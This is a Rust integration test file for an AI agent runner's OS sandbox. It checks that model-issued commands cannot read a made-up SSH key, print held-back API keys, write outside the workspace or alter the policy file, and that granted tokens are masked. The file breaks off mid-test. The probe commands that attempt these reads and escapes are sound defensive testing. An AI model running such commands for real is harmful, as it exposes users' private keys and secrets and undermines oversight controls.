//! Sessions in the `os` setting: the sandbox is checked before line 0, line 0 says what it
//! holds, and every command, resumed ones too, runs inside it.

use std::fs;
use std::os::unix::net::UnixListener;
use std::path::Path;

use halter_core::approval::SettledBy;
use halter_core::boundary::Boundary;
use halter_core::changed_profile::ChangedProfile;
use halter_core::event::Entry;
use halter_core::network_use::{HostRefusal, NetworkUse, RefusedHost};
use halter_core::resume::StoppedSession;
use halter_core::sandbox_setting::SandboxSetting;
use jiff::Timestamp;
use serde_json::json;

use crate::model_server::{ModelServer, text, tool_call};
use crate::scratch::{KEY, Scratch, last_error_line, output};
use crate::stored_keys::store_a_key_for;

const TASK: &str = "Look around.";

/// A made-up private key in the scratch home folder, which no command may read.
const SECRET: &str = "made-up-private-key";

/// A command that tries to read the key, write beside the workspace and print the API key's
/// variable, then says it got to its end.
const PROBE: &str = "cat ~/.ssh/id_test; touch ../beside.txt; echo \"key=$EXAMPLE_API_KEY\"; \
                     echo probe-ended";

fn scratch_with_key(base_url: &str) -> Scratch {
    let scratch = Scratch::new(base_url);
    let ssh = scratch.path().join("home/.ssh");
    fs::create_dir_all(&ssh).unwrap();
    fs::write(ssh.join("id_test"), SECRET).unwrap();
    scratch
}

fn first_boundary(scratch: &Scratch) -> Boundary {
    let lines = scratch.lines();
    let Entry::SessionStarted(manifest) = &lines[0].entry else {
        panic!("line 0 is not the manifest: {:?}", lines[0].entry);
    };
    manifest
        .boundary
        .clone()
        .expect("line 0 records the boundary")
}

/// Puts a link to `kept` in the place of the scratch home's policy file.
fn lead_the_policy_file_to(kept: &Path, scratch: &Scratch) {
    let link = scratch.path().join("home/.halter/policy.toml");
    fs::create_dir_all(link.parent().unwrap()).unwrap();
    if link.exists() {
        fs::remove_file(&link).unwrap();
    }
    std::os::unix::fs::symlink(kept, link).unwrap();
}

/// Every command's output in the record, in order.
fn outputs(scratch: &Scratch) -> Vec<String> {
    scratch
        .lines()
        .into_iter()
        .filter_map(|line| match line.entry {
            Entry::ToolCallFinished { output, .. } => Some(output),
            _ => None,
        })
        .collect()
}

fn assert_held(output: &str, scratch: &Scratch) {
    assert!(output.contains("probe-ended"), "{output}");
    assert!(!output.contains(SECRET), "{output}");
    assert!(!output.contains(KEY), "{output}");
    assert!(!scratch.path().join("beside.txt").exists());
}

#[test]
fn every_command_of_an_os_session_runs_in_the_sandbox_line_0_describes() {
    let server = ModelServer::start(vec![
        tool_call("call_1", "shell", &json!({"command": PROBE})),
        text("Done."),
    ]);
    let scratch = scratch_with_key(&server.base_url);

    let run = output(scratch.run(TASK, &["--sandbox", "os"]));

    assert_eq!(run.status.code(), Some(0), "{run:?}");
    assert_held(&outputs(&scratch)[0], &scratch);
    let boundary = first_boundary(&scratch);
    assert_eq!(boundary.sandbox, SandboxSetting::Os);
    assert!(boundary.sandbox_tool.is_some());
    let workspace = scratch.workspace().canonicalize().unwrap();
    assert_eq!(boundary.writable[0], workspace.to_str().unwrap());
    let ssh = scratch.path().join("home/.ssh");
    assert!(boundary.hidden.contains(&ssh.to_str().unwrap().to_owned()));
    assert!(
        boundary
            .environment
            .held_back
            .contains(&"EXAMPLE_API_KEY".to_owned())
    );
    assert!(boundary.environment.passed.contains(&"TMPDIR".to_owned()));
    let temp = scratch.path().join("home/.halter/temp");
    assert_eq!(
        fs::read_dir(temp).unwrap().count(),
        0,
        "the session's temp is removed"
    );
}

#[cfg(target_os = "macos")]
#[test]
fn apples_compiler_works_and_keeps_its_files_in_the_sessions_own_folders() {
    // The module is one of its own, so that the compiler builds no large one of the system's.
    let build = "echo 'int main(void) { return 7; }' > seven.c && cc seven.c -o seven; ./seven; \
                 echo \"ran=$?\"; \
                 echo 'module eight { header \"eight.h\" }' > module.modulemap; \
                 echo 'enum { EIGHT = 8 };' > eight.h; \
                 printf '@import eight;\\nint main(void) { return EIGHT; }\\n' > eight.m; \
                 cc -fmodules -I. eight.m -o eight; ./eight; echo \"ran=$?\"; \
                 printf 'nine:\\n\\t@cc -DNINE=9 nine.c -o nine\\n' > Makefile; \
                 echo 'int main(void) { return NINE; }' > nine.c; make; ./nine; echo \"ran=$?\"; \
                 git --version | cut -d' ' -f1; ls \"$CLANG_MODULE_CACHE_PATH\" | grep -c .";
    let server = ModelServer::start(vec![
        tool_call("call_1", "shell", &json!({"command": build})),
        text("Done."),
    ]);
    let scratch = Scratch::new(&server.base_url);

    let run = output(scratch.run(TASK, &["--sandbox", "os"]));

    assert_eq!(run.status.code(), Some(0), "{run:?}");
    let printed = &outputs(&scratch)[0];
    // A line of the compiler's would say what it was refused.
    let cached = printed.strip_prefix("exit code 0\nran=7\nran=8\nran=9\ngit\n");
    let cached = cached.map(|count| count.trim().parse::<usize>().unwrap());
    assert!(cached.is_some_and(|count| count > 0), "{printed}");
}

#[test]
fn commands_can_neither_read_nor_change_the_policy_file_behind_its_link() {
    let probe = "cat ../dotfiles/policy.toml ~/.halter/policy.toml; \
                 echo '[rules]' > ../dotfiles/policy.toml; echo probe-ended";
    let server = ModelServer::start(vec![
        tool_call("call_1", "shell", &json!({"command": probe})),
        text("Done."),
    ]);
    let scratch = Scratch::new(&server.base_url);
    let policy = "[environment]\npass = [\"MADE_UP_NAME\"]\n";
    let kept = scratch.path().join("dotfiles/policy.toml");
    fs::create_dir_all(kept.parent().unwrap()).unwrap();
    fs::write(&kept, policy).unwrap();
    lead_the_policy_file_to(&kept, &scratch);

    let run = output(scratch.run(TASK, &["--sandbox", "os"]));

    assert_eq!(run.status.code(), Some(0), "{}", last_error_line(&run));
    let printed = &outputs(&scratch)[0];
    assert!(printed.contains("probe-ended"), "{printed}");
    assert!(!printed.contains("MADE_UP_NAME"), "{printed}");
    assert_eq!(fs::read_to_string(&kept).unwrap(), policy);
}

#[test]
fn a_result_says_that_the_sandbox_closed_the_file_an_error_names() {
    let server = ModelServer::start(vec![
        tool_call(
            "call_1",
            "shell",
            &json!({"command": "cat ~/.halter/policy.toml"}),
        ),
        text("Done."),
    ]);
    let scratch = Scratch::new(&server.base_url);

    let run = output(scratch.run(TASK, &["--sandbox", "os"]));

    assert_eq!(run.status.code(), Some(0), "{}", last_error_line(&run));
    let printed = &outputs(&scratch)[0];
    let said = printed.lines().last().unwrap();
    assert!(said.starts_with("Halter's sandbox closes /"), "{printed}");
    assert!(
        said.contains("/.halter/policy.toml to commands"),
        "{printed}"
    );
}

#[test]
fn a_policy_file_that_leads_into_the_workspace_stops_the_session() {
    let server = ModelServer::start(vec![]);
    let scratch = Scratch::new(&server.base_url);
    let kept = scratch.workspace().join("policy.toml");
    fs::write(&kept, "").unwrap();
    lead_the_policy_file_to(&kept, &scratch);

    let run = output(scratch.run(TASK, &["--sandbox", "os"]));

    assert_ne!(run.status.code(), Some(0));
    let error = last_error_line(&run);
    assert!(
        error.contains("which a command could change for the next session"),
        "{error}"
    );
}

#[test]
fn an_os_session_makes_its_edits_in_the_sandbox() {
    let server = ModelServer::start(vec![
        tool_call(
            "call_1",
            "edit",
            &json!({"path": "notes.txt", "old_text": "", "new_text": "kept\n"}),
        ),
        tool_call(
            "call_2",
            "edit",
            &json!({"path": "../beside.txt", "old_text": "", "new_text": "escaped\n"}),
        ),
        text("Done."),
    ]);
    let scratch = scratch_with_key(&server.base_url);

    let run = output(scratch.run(TASK, &["--sandbox", "os"]));

    assert_eq!(run.status.code(), Some(0), "{}", last_error_line(&run));
    assert_eq!(
        fs::read_to_string(scratch.workspace().join("notes.txt")).unwrap(),
        "kept\n"
    );
    assert!(!scratch.path().join("beside.txt").exists());
    let results = outputs(&scratch);
    assert_eq!(results[0], "created notes.txt with 1 line");
    assert!(results[1].contains("../beside.txt"), "{}", results[1]);
}

#[test]
fn a_resumed_os_session_runs_its_commands_in_the_sandbox_again() {
    let server = ModelServer::start(vec![
        text("Nothing yet."),
        tool_call("call_1", "shell", &json!({"command": PROBE})),
        text("Done."),
    ]);
    let scratch = scratch_with_key(&server.base_url);
    let first = output(scratch.run(TASK, &["--sandbox", "os"]));
    assert_eq!(first.status.code(), Some(0), "{}", last_error_line(&first));

    let second = output(scratch.resume(&["Look again."]));

    assert_eq!(
        second.status.code(),
        Some(0),
        "{}",
        last_error_line(&second)
    );
    assert_held(&outputs(&scratch)[0], &scratch);
    let resumed: Vec<_> = scratch
        .lines()
        .into_iter()
        .filter_map(|line| match line.entry {
            Entry::SessionResumed { boundary, .. } => Some(boundary),
            _ => None,
        })
        .collect();
    assert_eq!(resumed, vec![None], "the same sandbox, so no new boundary");
}

#[cfg(target_os = "linux")]
#[test]
fn a_policy_that_sets_the_os_sandbox_stops_the_run_when_the_named_bubblewrap_is_missing() {
    let scratch = Scratch::new("http://127.0.0.1:9/v1");
    let policy = scratch.path().join("home/.halter/policy.toml");
    fs::create_dir_all(policy.parent().unwrap()).unwrap();
    fs::write(&policy, "sandbox = \"os\"\n").unwrap();
    let missing = scratch.path().join("bwrap");
    let mut run = scratch.run(TASK, &[]);
    run.env("HALTER_BWRAP", &missing);

    let output = output(run);

    assert_eq!(output.status.code(), Some(2));
    assert_eq!(
        last_error_line(&output),
        format!(
            "halter: the os sandbox: HALTER_BWRAP must name bubblewrap's file by its absolute \
             path, and {} is not one",
            missing.display()
        )
    );
    assert!(!scratch.sessions().exists());
}

#[cfg(target_os = "linux")]
#[test]
fn a_bubblewrap_that_commands_could_change_is_refused() {
    let scratch = Scratch::new("http://127.0.0.1:9/v1");
    let bwrap = scratch.workspace().join("bwrap");
    fs::write(&bwrap, "#!/bin/sh\necho bubblewrap 0.9.0\n").unwrap();
    fs::set_permissions(&bwrap, std::os::unix::fs::PermissionsExt::from_mode(0o755)).unwrap();
    let mut run = scratch.run(TASK, &["--sandbox", "os"]);
    run.env("HALTER_BWRAP", &bwrap);

    let output = output(run);

    assert_eq!(output.status.code(), Some(2));
    let error = last_error_line(&output);
    assert!(
        error.contains(&format!("bubblewrap {} lies inside", bwrap.display())),
        "{error}"
    );
    assert_eq!(fs::read_dir(scratch.sessions()).unwrap().count(), 0);
}

#[cfg(target_os = "linux")]
#[test]
fn a_sandbox_that_cannot_start_stops_the_run_before_line_0() {
    let scratch = Scratch::new("http://127.0.0.1:9/v1");
    // A stand-in that reports a new enough version and then fails as a blocked bubblewrap does.
    let programs = scratch.path().join("programs");
    fs::create_dir_all(&programs).unwrap();
    let bwrap = programs.join("bwrap");
    fs::write(
        &bwrap,
        "#!/bin/sh\n[ \"$1\" = --version ] && { echo bubblewrap 0.9.0; exit 0; }\n\
         echo 'bwrap: setting up uid map: Permission denied' >&2\nexit 1\n",
    )
    .unwrap();
    fs::set_permissions(&bwrap, std::os::unix::fs::PermissionsExt::from_mode(0o755)).unwrap();
    let mut run = scratch.run(TASK, &["--sandbox", "os"]);
    run.env("HALTER_BWRAP", &bwrap);

    let output = output(run);

    assert_eq!(output.status.code(), Some(2));
    let error = last_error_line(&output);
    assert!(error.contains("setting up uid map"), "{error}");
    assert!(
        error.contains("apparmor_restrict_unprivileged_userns"),
        "{error}"
    );
    assert_eq!(fs::read_dir(scratch.sessions()).unwrap().count(), 0);
}

#[cfg(target_os = "linux")]
#[test]
fn a_temporary_folder_removed_while_a_session_is_opened_again_is_made_again() {
    let server = ModelServer::start(vec![
        text("Done."),
        tool_call(
            "call_1",
            "shell",
            &json!({"command": "echo kept > \"$TMPDIR/note\" && cat \"$TMPDIR/note\""}),
        ),
        text("Done."),
    ]);
    let scratch = Scratch::new(&server.base_url);
    let first = output(scratch.run(TASK, &["--sandbox", "os"]));
    assert_eq!(first.status.code(), Some(0), "{first:?}");
    // Stands for a Halter that is closing the session: until the resume is in the record, the
    // folder goes after each start of the sandbox.
    let bwrap = scratch.path().join("bwrap");
    let session_id = scratch.session_id();
    fs::write(
        &bwrap,
        format!(
            "#!/bin/sh\n\
             grep -q '\"session_resumed\"' '{record}' && exec bwrap \"$@\"\n\
             mkdir -p '{temp}'\nbwrap \"$@\"\nended=$?\nrm -r '{temp}'\nexit $ended\n",
            record = scratch
                .sessions()
                .join(&session_id)
                .join("record.jsonl")
                .display(),
            temp = scratch
                .path()
                .join("home/.halter/temp")
                .join(&session_id)
                .display(),
        ),
    )
    .unwrap();
    fs::set_permissions(&bwrap, std::os::unix::fs::PermissionsExt::from_mode(0o755)).unwrap();
    let mut resume = scratch.resume(&["Write a note."]);
    resume.env("HALTER_BWRAP", &bwrap);

    let resumed = output(resume);

    assert_eq!(resumed.status.code(), Some(0), "{resumed:?}");
    let shown = outputs(&scratch);
    assert!(shown[0].contains("kept"), "{shown:?}");
}

#[test]
fn a_link_in_place_of_the_projects_cache_folder_stops_the_run() {
    let server = ModelServer::start(vec![text("Done.")]);
    let scratch = Scratch::new(&server.base_url);
    let first = output(scratch.run(TASK, &["--sandbox", "os"]));
    assert_eq!(first.status.code(), Some(0), "{first:?}");
    let caches = scratch.path().join("home/.halter/cache");
    let cache = fs::read_dir(caches)
        .unwrap()
        .next()
        .unwrap()
        .unwrap()
        .path();
    fs::remove_dir_all(&cache).unwrap();
    std::os::unix::fs::symlink(scratch.path(), &cache).unwrap();

    let second = output(scratch.run(TASK, &["--sandbox", "os"]));

    assert_eq!(second.status.code(), Some(2));
    let error = last_error_line(&second);
    assert!(
        error.contains(&format!("{} is a link", cache.display())),
        "{error}"
    );
}

#[test]
fn a_session_whose_workspace_became_a_link_is_not_resumed() {
    let server = ModelServer::start(vec![text("Done.")]);
    let scratch = Scratch::new(&server.base_url);
    let first = output(scratch.run(TASK, &["--sandbox", "os"]));
    assert_eq!(first.status.code(), Some(0), "{first:?}");
    let workspace = scratch.workspace();
    let aside = scratch.path().join("aside");
    fs::rename(&workspace, &aside).unwrap();
    std::os::unix::fs::symlink(&aside, &workspace).unwrap();

    let resumed = output(scratch.resume(&["Look again."]));

    assert_eq!(resumed.status.code(), Some(2));
    let error = last_error_line(&resumed);
    assert!(error.contains("now leads to"), "{error}");
}

#[test]
fn a_file_left_open_by_halters_parent_does_not_reach_a_command() {
    use std::os::fd::AsRawFd;

    let file = fs::File::open(env!("CARGO_MANIFEST_DIR")).unwrap();
    // Not marked to close when a program starts, as a careless parent might leave it.
    nix::fcntl::fcntl(
        &file,
        nix::fcntl::FcntlArg::F_SETFD(nix::fcntl::FdFlag::empty()),
    )
    .unwrap();
    let probe = format!(
        "[ -e /dev/fd/{} ] && echo reached || echo closed",
        file.as_raw_fd()
    );
    for setting in ["os", "outside"] {
        let server = ModelServer::start(vec![
            tool_call("call_1", "shell", &json!({"command": probe})),
            text("Done."),
        ]);
        let scratch = Scratch::new(&server.base_url);

        let run = output(scratch.run(TASK, &["--sandbox", setting]));

        assert_eq!(run.status.code(), Some(0), "{setting}: {run:?}");
        let shown = outputs(&scratch);
        assert!(shown[0].contains("closed"), "{setting}: {shown:?}");
    }
    drop(file);
}

/// A made-up token, granted by name in the tests below.
const TOKEN: &str = "made-up-ci-token-0123456789";

/// `halter run` in the `os` setting with `CI_TOKEN` set and granted, and `extra` flags after.
fn run_granted(scratch: &Scratch, extra: &[&str]) -> std::process::Output {
    run_granted_value(TOKEN, scratch, extra)
}

/// As `run_granted`, with `token` as the value.
fn run_granted_value(token: &str, scratch: &Scratch, extra: &[&str]) -> std::process::Output {
    let mut args = vec!["--sandbox", "os", "--hand-over", "CI_TOKEN"];
    args.extend_from_slice(extra);
    let mut run = scratch.run(TASK, &args);
    run.env("CI_TOKEN", token);
    output(run)
}

#[test]
fn a_granted_credential_reaches_only_the_call_that_lists_it() {
    let print = "echo \"token=$CI_TOKEN\"";
    let server = ModelServer::start(vec![
        tool_call("call_1", "shell", &json!({"command": print})),
        tool_call(
            "call_2",
            "shell",
            &json!({"command": print, "grants": ["CI_TOKEN"]}),
        ),
        tool_call("call_3", "shell", &json!({"command": print})),
        text("Done."),
    ]);
    let scratch = scratch_with_key(&server.base_url);

    let run = run_granted(&scratch, &["--when-asked", "allow"]);

    assert_eq!(run.status.code(), Some(0), "{}", last_error_line(&run));
    let results = outputs(&scratch);
    assert_eq!(results[0], "exit code 0\ntoken=\n");
    assert_eq!(results[1], "exit code 0\ntoken=[CI_TOKEN]\n");
    assert_eq!(results[2], "exit code 0\ntoken=\n");
    let stderr = String::from_utf8_lossy(&run.stderr);
    assert!(
        stderr.contains("This session is granted CI_TOKEN"),
        "{stderr}"
    );
    let boundary = first_boundary(&scratch);
    assert_eq!(boundary.environment.granted, ["CI_TOKEN"]);
    assert!(
        !boundary
            .environment
            .held_back
            .contains(&"CI_TOKEN".to_owned())
    );
    let Entry::SessionStarted(manifest) = &scratch.lines()[0].entry else {
        panic!("line 0 is not the manifest");
    };
    assert!(manifest.prompt.text.contains("this session: CI_TOKEN."));
}

#[test]
fn a_command_that_lists_a_grant_holds_a_stand_in_and_never_the_credential() {
    let keep = "printf '%s' \"$NPM_TOKEN\" > kept; env > all; echo \"token=$NPM_TOKEN\"";
    let input = json!({"command": keep, "grants": ["NPM_TOKEN"]});
    let server = ModelServer::start(vec![tool_call("call_1", "shell", &input), text("Done.")]);
    let scratch = scratch_with_key(&server.base_url);
    let flags = [
        "--sandbox",
        "os",
        "--grant",
        "NPM_TOKEN",
        "--when-asked",
        "allow",
    ];
    let mut run = scratch.run(TASK, &flags);
    run.env("NPM_TOKEN", TOKEN);
    let run = output(run);

    assert_eq!(run.status.code(), Some(0), "{}", last_error_line(&run));
    let kept = |name: &str| std::fs::read_to_string(scratch.workspace().join(name)).unwrap();
    let stand_in = kept("kept");
    assert_eq!(stand_in.len(), TOKEN.len());
    assert_ne!(stand_in, TOKEN);
    let all = kept("all");
    assert!(all.contains(&format!("NPM_TOKEN={stand_in}\n")), "{all}");
    assert!(!all.contains(TOKEN), "{all}");
    assert_eq!(outputs(&scratch)[0], "exit code 0\ntoken=[NPM_TOKEN]\n");
    let Entry::SessionStarted(manifest) = &scratch.lines()[0].entry else {
        panic!("line 0 is not the manifest");
    };
    let prompt = &manifest.prompt.text;
    assert!(prompt.contains("NPM_TOKEN"), "{prompt}");
    assert!(prompt.contains("stand-in"), "{prompt}");
    let left: Vec<_> = std::fs::read_dir(scratch.path().join("home/.halter/temp"))
        .unwrap()
        .map(|file| file.unwrap().file_name())
        .collect();
    assert!(
        !left
            .iter()
            .any(|name| name.to_string_lossy().contains("certificates")),
        "{left:?}"
    );
}

#[test]
fn the_record_says_which_check_let_each_command_start() {
    let grants = json!({"command": "true", "grants": ["CI_TOKEN"]});
    let server = ModelServer::start(vec![
        tool_call("call_1", "shell", &json!({"command": "true"})),
        tool_call("call_2", "shell", &grants),
        tool_call("call_3", "shell", &json!({"command": "date"})),
        text("Done."),
    ]);
    let scratch = Scratch::new(&server.base_url);
    let halter_home = scratch.path().join("home/.halter");
    fs::create_dir_all(&halter_home).unwrap();
    let policy = format!(
        "[rules]\nask = [[\"date\"]]\n\n\
         [[project]]\npath = \"{}\"\ngrant_use = {{ CI_TOKEN = \"free\" }}\n",
        scratch.workspace().display()
    );
    fs::write(halter_home.join("policy.toml"), policy).unwrap();

    let run = run_granted(&scratch, &["--when-asked", "allow"]);

    assert_eq!(run.status.code(), Some(0), "{}", last_error_line(&run));
    let settled: Vec<Option<SettledBy>> = scratch
        .lines()
        .into_iter()
        .filter_map(|line| match line.entry {
            Entry::ToolCallStarted { settled_by, .. } => Some(settled_by),
            _ => None,
        })
        .collect();
    assert_eq!(
        settled,
        [
            Some(SettledBy::NothingToDecide),
            Some(SettledBy::EarlierAnswer),
            Some(SettledBy::Question),
        ]
    );
}

#[test]
fn the_model_is_told_to_credit_halter_unless_the_policy_says_no() {
    for (policy, credits) in [("", true), ("credit = false\n", false)] {
        let server = ModelServer::start(vec![text("Done.")]);
        let scratch = Scratch::new(&server.base_url);
        let file = scratch.path().join("home/.halter/policy.toml");
        fs::create_dir_all(file.parent().unwrap()).unwrap();
        fs::write(&file, policy).unwrap();

        let run = output(scratch.run(TASK, &["--sandbox", "os"]));

        assert_eq!(run.status.code(), Some(0), "{}", last_error_line(&run));
        let Entry::SessionStarted(manifest) = &scratch.lines()[0].entry else {
            panic!("line 0 is not the manifest");
        };
        let told = manifest.prompt.text.contains("Co-Authored-By: Halter <");
        assert_eq!(told, credits, "{policy}");
    }
}

#[test]
fn a_granted_value_is_masked_in_every_result() {
    let server = ModelServer::start(vec![
        tool_call(
            "call_1",
            "edit",
            &json!({"path": format!("{TOKEN}.txt"), "old_text": "", "new_text": "x\n"}),
        ),
        // Output that ends part way into the value is held back until the command ends.
        tool_call(
            "call_2",
            "shell",
            &json!({"command": "printf made-up-ci", "grants": ["CI_TOKEN"]}),
        ),
        // Refused when it is planned, with the path in the refusal.
        tool_call(
            "call_3",
            "edit",
            &json!({"path": format!("{TOKEN}.txt"), "old_text": "absent", "new_text": "y"}),
        ),
        text("Done."),
    ]);
    let scratch = scratch_with_key(&server.base_url);

    let run = run_granted(&scratch, &["--when-asked", "allow"]);

    assert_eq!(run.status.code(), Some(0), "{}", last_error_line(&run));
    let results = outputs(&scratch);
    assert_eq!(results[0], "created [CI_TOKEN].txt with 1 line");
    assert_eq!(results[1], "exit code 0\nmade-up-ci");
    assert!(!results[2].contains(TOKEN), "{}", results[2]);
    assert!(results[2].contains("[CI_TOKEN].txt"), "{}", results[2]);
}

#[test]
fn the_check_gets_no_credential_and_what_it_finds_of_one_is_masked() {
    let server = ModelServer::start(vec![
        tool_call(
            "call_1",
            "shell",
            &json!({"command": "echo \"$CI_TOKEN\" > left", "grants": ["CI_TOKEN"]}),
        ),
        text("Done."),
        tool_call("call_2", "shell", &json!({"command": "touch fixed"})),
        text("Fixed."),
    ]);
    let scratch = scratch_with_key(&server.base_url);

    let check = "echo \"token=$CI_TOKEN\"; cat left; test -f fixed";
    let run = run_granted(&scratch, &["--when-asked", "allow", "--check", check]);

    assert_eq!(run.status.code(), Some(0), "{}", last_error_line(&run));
    let gave = "exit code 1\ntoken=\n[CI_TOKEN]\n";
    let lines = scratch.lines();
    let second = lines
        .iter()
        .filter_map(|line| match &line.entry {
            Entry::CheckFinished { output, .. } => Some(output.as_str()),
            _ => None,
        })
        .nth(1);
    assert_eq!(second, Some(gave));
    let told = server.requests()[2].body.to_string();
    assert!(told.contains("[CI_TOKEN]"), "{told}");
    assert!(!told.contains(TOKEN), "{told}");
}

#[test]
fn a_call_that_lists_a_grant_needs_a_decision() {
    let server = ModelServer::start(vec![
        tool_call(
            "call_1",
            "shell",
            &json!({"command": "echo ran > ran.txt", "grants": ["CI_TOKEN"]}),
        ),
        text("Done."),
    ]);
    let scratch = scratch_with_key(&server.base_url);

    let run = run_granted(&scratch, &["--when-asked", "refuse"]);

    assert_eq!(run.status.code(), Some(0), "{}", last_error_line(&run));
    assert!(!scratch.workspace().join("ran.txt").exists());
    assert!(
        outputs(&scratch)[0].contains("uses the credential CI_TOKEN"),
        "{}",
        outputs(&scratch)[0]
    );
}

#[test]
fn a_repeat_of_a_command_cut_off_with_a_credential_asks_until_it_runs_again() {
    let deploy = json!({"command": "echo ran >> ran.txt", "grants": ["CI_TOKEN"]});
    let server = ModelServer::start(vec![
        tool_call("call_1", "shell", &deploy),
        text("Deployed."),
        tool_call("call_2", "shell", &deploy),
        text("Refused."),
        tool_call("call_3", "shell", &deploy),
        tool_call("call_4", "shell", &deploy),
        text("Done."),
    ]);
    let scratch = scratch_with_key(&server.base_url);
    let policy = scratch.path().join("home/.halter/policy.toml");
    fs::create_dir_all(policy.parent().unwrap()).unwrap();
    let project = scratch.workspace();
    let free = format!(
        "[[project]]\npath = {:?}\ngrant_use = {{ CI_TOKEN = \"free\" }}\n",
        project.to_str().unwrap()
    );
    fs::write(&policy, free).unwrap();
    let first = run_granted(&scratch, &["--when-asked", "refuse"]);
    assert_eq!(first.status.code(), Some(0), "{}", last_error_line(&first));
    // The record as a kill leaves it while the command runs.
    let record = scratch.record();
    let cut = record.find("\"tool_call_finished\"").unwrap();
    let cut = record[..cut].rfind('\n').unwrap() + 1;
    let sessions = scratch.sessions().join(scratch.session_id());
    fs::write(sessions.join("record.jsonl"), &record[..cut]).unwrap();
    let resume = |args: &[&str]| {
        let mut resume = scratch.resume(&[args, &["--hand-over", "CI_TOKEN"]].concat());
        resume.env("CI_TOKEN", TOKEN);
        let resumed = output(resume);
        assert_eq!(
            resumed.status.code(),
            Some(0),
            "{}",
            last_error_line(&resumed)
        );
    };

    // Closing the cut-off command waits for real time only when it had a checkpoint.
    resume(&["--when-asked", "refuse", "--no-checkpoints"]);

    let refused = outputs(&scratch).pop().unwrap();
    assert!(
        refused.contains("is word for word a command that held CI_TOKEN, started at "),
        "{refused}"
    );
    let ran = scratch.workspace().join("ran.txt");
    assert_eq!(fs::read_to_string(&ran).unwrap(), "ran\n");

    resume(&["again", "--when-asked", "allow"]);

    assert_eq!(fs::read_to_string(&ran).unwrap(), "ran\nran\nran\n");
    let asked: Vec<String> = scratch
        .lines()
        .into_iter()
        .filter_map(|line| match line.entry {
            Entry::ApprovalRequested { call_id, .. } => Some(call_id),
            _ => None,
        })
        .collect();
    assert_eq!(asked, ["call_2", "call_3"]);
}

#[test]
fn a_questioned_script_with_a_credential_in_its_name_is_refused_without_the_value() {
    let leave = "echo 'echo ran > ran.txt' > \"$CI_TOKEN.sh\" && ln -s \"$CI_TOKEN.sh\" run.sh";
    let server = ModelServer::start(vec![
        tool_call(
            "call_1",
            "shell",
            &json!({"command": leave, "grants": ["CI_TOKEN"]}),
        ),
        tool_call("call_2", "shell", &json!({"command": "sh run.sh"})),
        text("Done."),
    ]);
    let scratch = scratch_with_key(&server.base_url);
    let policy = scratch.path().join("home/.halter/policy.toml");
    fs::create_dir_all(policy.parent().unwrap()).unwrap();
    fs::write(&policy, "[rules]\nask = [[\"sh\"]]\n").unwrap();

    let run = run_granted(&scratch, &["--when-asked", "allow"]);

    assert_eq!(run.status.code(), Some(0), "{}", last_error_line(&run));
    let refused = &outputs(&scratch)[1];
    let why = "([CI_TOKEN].sh has a credential's value in its path)";
    assert!(refused.contains(why), "{refused}");
    assert!(!scratch.workspace().join("ran.txt").exists());
    assert!(!scratch.record().contains(TOKEN));
}

#[test]
fn a_resume_warns_of_a_credential_it_cannot_look_for() {
    let server = ModelServer::start((0..4).map(|_| text("Done.")).collect());
    let scratch = scratch_with_key(&server.base_url);
    run_granted(&scratch, &[]);

    for (value, warned) in [
        (None, true),
        (Some("7 bytes"), true),
        (Some("8 bytes."), false),
    ] {
        let mut resume = scratch.resume(&["again"]);
        resume.envs(value.map(|value| ("CI_TOKEN", value)));
        let resumed = output(resume);
        let said = String::from_utf8_lossy(&resumed.stderr);
        assert_eq!(resumed.status.code(), Some(0), "{said}");
        let warning = "warning: CI_TOKEN was granted to this session at its start";
        assert_eq!(said.contains(warning), warned, "{said}");
    }
}

#[test]
fn a_call_that_lists_a_name_not_granted_is_refused() {
    let server = ModelServer::start(vec![
        tool_call(
            "call_1",
            "shell",
            &json!({"command": "echo ran > ran.txt", "grants": ["OTHER_TOKEN"]}),
        ),
        text("Done."),
    ]);
    let scratch = scratch_with_key(&server.base_url);

    let run = run_granted(&scratch, &["--when-asked", "allow"]);

    assert_eq!(run.status.code(), Some(0), "{}", last_error_line(&run));
    assert!(!scratch.workspace().join("ran.txt").exists());
    assert!(
        outputs(&scratch)[0].contains("which the user did not grant to this session"),
        "{}",
        outputs(&scratch)[0]
    );
}

#[test]
fn a_grant_that_cannot_be_kept_stops_the_run_and_says_why() {
    let address = "postgres://shop:made-up-password-0123@db.example/shop";
    for (flags, value, said) in [
        (
            &["--sandbox", "outside", "--grant", "CI_TOKEN"][..],
            Some(TOKEN),
            "need --sandbox os",
        ),
        (
            &["--sandbox", "outside", "--hand-over", "CI_TOKEN"],
            Some(TOKEN),
            "need --sandbox os",
        ),
        (
            &["--sandbox", "os", "--grant", "CI_TOKEN"],
            None,
            "the variable CI_TOKEN is not set",
        ),
        (
            &["--sandbox", "os", "--grant", "CI_TOKEN"],
            Some(address),
            "it is an address with a password in it",
        ),
        (
            &["--sandbox", "os", "--grant", "CI_TOKEN"],
            Some("4930"),
            "it is too short for a stand-in",
        ),
        (
            &[
                "--sandbox",
                "os",
                "--grant",
                "CI_TOKEN",
                "--hand-over",
                "CI_TOKEN",
            ],
            Some(TOKEN),
            "leave one of the two out",
        ),
    ] {
        let scratch = Scratch::new("http://127.0.0.1:9/v1");
        let mut run = scratch.run(TASK, flags);
        run.envs(value.map(|value| ("CI_TOKEN", value)));
        let run = output(run);
        assert_eq!(run.status.code(), Some(2), "{flags:?}");
        let error = last_error_line(&run);
        assert!(error.contains(said), "{error}");
        assert!(value.is_none_or(|value| !error.contains(value)), "{error}");
    }
}

#[test]
fn certificates_of_this_machine_that_cannot_be_read_are_told_of() {
    let server = ModelServer::start(vec![text("Done.")]);
    let scratch = scratch_with_key(&server.base_url);
    let made = rcgen::generate_simple_self_signed(vec!["shop.example".to_owned()]).unwrap();
    let file = scratch.path().join("certificates.pem");
    fs::write(&file, made.cert.pem()).unwrap();
    let mut run = scratch.run(TASK, &["--sandbox", "os", "--grant", "CI_TOKEN"]);
    run.env("CI_TOKEN", TOKEN);
    run.env("SSL_CERT_FILE", &file);
    run.env("SSL_CERT_DIR", scratch.path().join("gone"));
    let run = output(run);
    assert_eq!(run.status.code(), Some(0), "{}", last_error_line(&run));
    let error = String::from_utf8_lossy(&run.stderr);
    assert!(
        error.contains("Halter could not read all the certificates of this machine"),
        "{error}"
    );
    assert!(error.contains("gone"), "{error}");
}

#[test]
fn a_credential_of_a_server_cannot_be_granted() {
    let scratch = Scratch::new("http://127.0.0.1:9/v1");
    let policy = scratch.path().join("home/.halter/policy.toml");
    std::fs::write(
        policy,
        "[mcp.made-up]\ncommand = [\"/opt/made-up\"]\ncredentials = [\"CI_TOKEN\"]\n",
    )
    .unwrap();
